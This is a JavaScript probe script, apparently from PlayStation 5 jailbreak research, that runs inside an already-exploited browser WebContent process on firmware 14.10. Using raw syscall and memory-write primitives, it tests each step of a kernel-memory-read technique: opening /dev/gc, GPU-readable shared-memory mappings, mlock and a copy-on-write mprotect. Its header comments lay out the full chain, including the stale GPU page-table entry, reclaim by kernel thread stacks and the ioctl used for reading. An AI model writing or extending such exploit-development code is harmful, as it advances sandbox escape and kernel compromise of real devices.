// p914 -- can WebContent on 14.10 build a GPU-mapped, mlock'd MAP_PRIVATE shm page? (bench hex0x42424242, 2026-12-16)
//
// WHY: gist mja00/f9c4c2d5 (PS5 14.00) reads kernel memory from the sandboxed WebContent with a
// stale GPU PTE: shm_open + mmap(PROT_READ|PROT_GPU_READ, MAP_PRIVATE) + mlock + an mprotect that
// triggers the COW copy + ftruncate(0), then reclaim by kernel thread stacks and read through the
// GPU with ioctl(fd_gc, 0xC0108102). Every step is listed as reachable on 14.00. None of the
// gates has ever been measured on 14.10 from WebContent. What the repository holds:
//   284a (Lua loader, game process): 0xC0108102 was CALLED, valid page, and did not answer.
//   1475a: mmap prot 0..7 on /dev/gc and /dev/dmem0; prot >= 4 is EACCES. 0x10 was NOT called.
//   1479e: prot 0x10 through syscall 548 op 2: accepted on a device page, HANGS OR KILLS on an
//          anonymous page. "do not request it on an ordinary mapping".
//   GALBERIK_USERLAND_CROSSCHECK: the WebProcess jail denies /system. /dev/gc from WebContent is
//          unmeasured.
// So the gist's step 2 is a known probe-killer on this firmware if it is an ordinary mapping, and
// the device page is the one place 0x10 is known to be accepted. This probe walks the gates from
// the safest to the one that can kill, and emits each verdict BEFORE the next call.
//
//   r0  mmap one scratch page (477, anon) for every struct this probe needs; paint "/dev/gc"
//   r1  paint "/dev/gc" on the scratch page
//   r2  read the path back; open("/dev/gc", O_RDWR=2, 0)          -> gate 1: the jail
//   r2  mmap(0, 0x4000, PROT_READ|PROT_GPU_READ=0x11, MAP_SHARED=1, gcfd, 0)   -> gate 2: the
//       device pager and bit 4. A DEVICE page: the one shape 548 already showed accepting 0x10.
//   r3  shm_open(SHM_ANON=1, O_RDWR=2, 0); ftruncate(shmfd, 0x4000)             -> gate 3a
//   r4  mmap(0, 0x4000, 0x11, MAP_PRIVATE=2, shmfd, 0)   -> gate 3b: the gist's own mapping.
//       DANGEROUS SHAPE if it is an ordinary mapping: 1479e. The beacon that names the call is
//       flushed BEFORE it. Nothing reads or writes the returned range in this probe.
//   r5  mlock(p, 0x4000)                                  -> gate 4a
//   r6  mprotect(p, 0x4000, PROT_READ|PROT_WRITE|PROT_GPU_READ=0x13)   -> gate 4b, the CPU-only
//       change that triggers the COW copy in the gist. Flush first.
//   r7  summary
//
// errno is read only after a -1 (a success does not clear the slot). Re-assignable globals.
function gg_run() {
  const T = native_context.targets;
  const r = globalThis.POC_ROUND || 0;
  if (r === 0) globalThis.POC_ROUNDS = 10;   // rounds 0..9

  if (!globalThis.GG) {
    globalThis.GG = {
      MMAP: 477, OPEN: 5, CLOSE: 6, MPROTECT: 74, MLOCK: 203, FTRUNCATE: 480, SHM_OPEN: 482,
      PROT_R: 1, PROT_W: 2, PROT_GPU_R: 0x10, PROT_GPU_W: 0x20, MAP_SHARED: 1, MAP_PRIVATE: 2,
      O_RDWR: 2, MAP_ANON: 0x1000, page: 0, done: false,
      gcfd: 'na', e_gc: 'na', devmap: 'na', e_devmap: 'na', shmfd: 'na', e_shm: 'na',
      ftr: 'na', e_ftr: 'na', priv: 'na', e_priv: 'na', lock: 'na', e_lock: 'na', prot: 'na', e_prot: 'na',
    };
    const K = globalThis.GG;
    K.PATH = '/dev/gc';
  }
  const K = globalThis.GG;
  const P = globalThis.POC_PREV || [];
  const s64 = v => (v === undefined || v === null) ? 'na' : Number(BigInt.asIntN(64, typeof v === 'bigint' ? v : BigInt(v)));
  const getpid = () => [{ rax: SYSCALL.getpid, address: T.syscall_wrapper, args: [] }];
  const call = (address, args) => ({ address: address, args: args });
  const sc = (id, args) => ({ rax: id, address: T.syscall_wrapper, args: args });
  const store = (val, addr) => ({ rax: val, address: T.store_rax, args: [addr] });
  const errnoAt = (ptr) => {
    if (typeof ptr !== 'bigint' || ptr === 0n) return 'no_pointer';
    try {
      const b = read_memory(Number(ptr), 4, 'ERRNO_GG');
      return String((b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)) >>> 0);
    } catch (e) { return 'read_failed'; }
  };
  const code = (ret, e) => (ret === -1) ? e : (ret === 'na' ? 'na' : '0');
  const bad = v => (v === 'na' || v === undefined || v === null);
  // paint the NUL-terminated path on the scratch page with store_rax, 8 bytes per item
  const paintPath = () => {
    const out = [];
    const bytes = [];
    for (let i = 0; i < K.PATH.length; i++) bytes.push(K.PATH.charCodeAt(i));
    bytes.push(0);
    while (bytes.length % 8) bytes.push(0);
    for (let i = 0; i < bytes.length; i += 8) {
      let q = 0n;
      for (let j = 7; j >= 0; j--) q = (q << 8n) | BigInt(bytes[i + j]);
      out.push(store(q, K.page + i));
    }
    return out;
  };
  const finish = (verdict, extra) => {
    beacon('GG_SUM', 'gcfd=' + K.gcfd + '|errno_open=' + code(K.gcfd, K.e_gc) +
      '|devmap=0x' + (bad(K.devmap) ? 'na' : (K.devmap >>> 0).toString(16)) + '|errno_devmap=' + code(K.devmap, K.e_devmap) +
      '|shmfd=' + K.shmfd + '|errno_shm=' + code(K.shmfd, K.e_shm) +
      '|ftruncate=' + K.ftr + '|errno_ftr=' + code(K.ftr, K.e_ftr) +
      '|privmap=0x' + (bad(K.priv) ? 'na' : (K.priv >>> 0).toString(16)) + '|errno_priv=' + code(K.priv, K.e_priv) +
      '|mlock=' + K.lock + '|errno_mlock=' + code(K.lock, K.e_lock) +
      '|mprotect=' + K.prot + '|errno_mprot=' + code(K.prot, K.e_prot) +
      '|verdict=' + verdict + '|done=1' + (extra ? '|' + extra : ''));
    flush_beacons();
    K.done = true;
  };

  let plan;
  if (r === 0) {
    plan = [sc(K.MMAP, [0, 0x4000, 3, K.MAP_ANON, 0xffffffff, 0])];
  } else if (r === 1) {
    K.page = s64(P[1]);
    const pageOk = Number.isSafeInteger(K.page) && K.page > 0x10000;
    beacon('GG_SETUP', 'page=0x' + (bad(K.page) ? 'na' : (K.page >>> 0).toString(16)) + '|done=1');
    flush_beacons();
    if (!pageOk) { finish('scratch_mmap_refused'); plan = getpid(); }
    else {
      plan = paintPath().concat([getpid()[0]]);
      beacon('GG_CALL', 'op=paint_path|len=' + K.PATH.length);
      flush_beacons();
    }
  } else if (r === 2) {
    if (K.done) { plan = getpid(); }
    else {
      // read the path back: the first 8 bytes are "/dev/gc\0"
      const b = read_memory(Number(K.page), 8, 'GG_PATH');
      let q = 0n;
      for (let i = 7; i >= 0; i--) q = (q << 8n) | BigInt(b[i]);
      const want = 0x0063672f7665642fn;                 // "/dev/gc\0" little-endian
      K.pathOk = (q === want);
      beacon('GG_WRITE', 'readback=' + (K.pathOk ? 'ok' : 'mismatch') + '|q0=0x' + q.toString(16) + '|done=1');
      flush_beacons();
      if (!K.pathOk) { finish('PATH_PAINT_FAILED'); plan = getpid(); }
      else {
        beacon('GG_CALL', 'op=open|path=page|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.OPEN, [K.page, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 3) {
    if (K.done) { plan = getpid(); }
    else {
      K.gcfd = s64(P[1]);
      K.e_gc = errnoAt(P[2]);
      beacon('GG_R1', 'open_gc=' + K.gcfd + '|errno=' + code(K.gcfd, K.e_gc) + '|done=1');
      flush_beacons();
      if (!(K.gcfd > 2 && K.gcfd < 64)) { finish('GC_OPEN_REFUSED'); plan = getpid(); }
      else {
        beacon('GG_CALL', 'op=mmap_dev|fd=' + K.gcfd + '|prot=0x11|MAP_SHARED|len=0x4000');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_GPU_R, K.MAP_SHARED, K.gcfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 4) {
    if (K.done) { plan = getpid(); }
    else {
      K.devmap = s64(P[1]);
      K.e_devmap = errnoAt(P[2]);
      beacon('GG_R2', 'mmap_dev=0x' + (bad(K.devmap) ? 'na' : (K.devmap >>> 0).toString(16)) + '|errno=' + code(K.devmap, K.e_devmap) + '|done=1');
      flush_beacons();
      if (K.devmap === -1) { finish('DEVICE_GPU_BIT_REFUSED'); plan = getpid(); }
      else {
        beacon('GG_CALL', 'op=shm_open|path=SHM_ANON|flags=O_RDWR');
        flush_beacons();
        plan = [sc(K.SHM_OPEN, [1, K.O_RDWR, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 5) {
    if (K.done) { plan = getpid(); }
    else {
      K.shmfd = s64(P[1]);
      K.e_shm = errnoAt(P[2]);
      beacon('GG_R3', 'shm_open=' + K.shmfd + '|errno=' + code(K.shmfd, K.e_shm) + '|done=1');
      flush_beacons();
      if (!(K.shmfd > 2 && K.shmfd < 64)) { finish('SHM_OPEN_REFUSED'); plan = getpid(); }
      else {
        plan = [sc(K.FTRUNCATE, [K.shmfd, 0x4000]), call(T.errno_fn, [])];
        beacon('GG_CALL', 'op=ftruncate|fd=' + K.shmfd + '|len=0x4000');
        flush_beacons();
      }
    }
  } else if (r === 6) {
    if (K.done) { plan = getpid(); }
    else {
      K.ftr = s64(P[1]);
      K.e_ftr = errnoAt(P[2]);
      beacon('GG_R4', 'ftruncate=' + K.ftr + '|errno=' + code(K.ftr, K.e_ftr) + '|done=1');
      flush_beacons();
      if (K.ftr === -1) { finish('FTRUNCATE_REFUSED'); plan = getpid(); }
      else {
        // THE DANGEROUS CALL: prot 0x10 on what may be an ordinary mapping (1479e). The beacon
        // naming it is flushed first, so a capture that ends here is the measurement.
        beacon('GG_CALL', 'op=mmap_priv|fd=' + K.shmfd + '|prot=0x11|MAP_PRIVATE|len=0x4000|warn=prot_0x10_on_shm');
        flush_beacons();
        plan = [sc(K.MMAP, [0, 0x4000, K.PROT_R | K.PROT_GPU_R, K.MAP_PRIVATE, K.shmfd, 0]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 7) {
    if (K.done) { plan = getpid(); }
    else {
      K.priv = s64(P[1]);
      K.e_priv = errnoAt(P[2]);
      beacon('GG_R5', 'mmap_priv=0x' + (bad(K.priv) ? 'na' : (K.priv >>> 0).toString(16)) + '|errno=' + code(K.priv, K.e_priv) + '|done=1');
      flush_beacons();
      if (K.priv === -1) { finish('SHM_GPU_BIT_REFUSED'); plan = getpid(); }
      else {
        beacon('GG_CALL', 'op=mlock|addr=0x' + (K.priv >>> 0).toString(16) + '|len=0x4000');
        flush_beacons();
        plan = [sc(K.MLOCK, [K.priv, 0x4000]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 8) {
    if (K.done) { plan = getpid(); }
    else {
      K.lock = s64(P[1]);
      K.e_lock = errnoAt(P[2]);
      beacon('GG_R6', 'mlock=' + K.lock + '|errno=' + code(K.lock, K.e_lock) + '|done=1');
      flush_beacons();
      if (K.lock === -1) { finish('MLOCK_REFUSED'); plan = getpid(); }
      else {
        beacon('GG_CALL', 'op=mprotect|addr=0x' + (K.priv >>> 0).toString(16) + '|prot=0x13|len=0x4000');
        flush_beacons();
        plan = [sc(K.MPROTECT, [K.priv, 0x4000, K.PROT_R | K.PROT_W | K.PROT_GPU_R]), call(T.errno_fn, [])];
      }
    }
  } else if (r === 9) {
    if (K.done) { plan = getpid(); }
    else {
      K.prot = s64(P[1]);
      K.e_prot = errnoAt(P[2]);
      const verdict = (K.prot === 0) ? 'ALL_GATES_OPEN' : 'MPROTECT_COW_REFUSED';
      finish(verdict, 'mprotect_raw=' + K.prot);
      plan = getpid();
    }
  } else {
    plan = getpid();
  }

  globalThis.POC_TAGS = ['call0', 'call1', 'call2'];
  return plan;
}

function gg_done() {
  return (globalThis.POC_ROUND || 0) >= 9 || (globalThis.GG && globalThis.GG.done === true);
}

var poc_run = gg_run;
var poc_done = gg_done;
